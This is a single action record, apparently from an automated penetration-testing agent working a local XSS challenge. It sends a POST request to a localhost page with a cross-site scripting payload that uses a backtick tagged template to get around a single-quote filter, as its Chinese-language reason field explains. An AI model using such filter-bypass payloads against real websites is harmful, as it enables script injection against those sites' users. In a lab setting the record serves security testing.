# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"上一包被过滤字符为单引号；改用反引号标签模板执行 alert`XSS`","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"name":"\";alert`XSS`;//"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32775/page"},"identifier":"post_xss_backtick"}
```

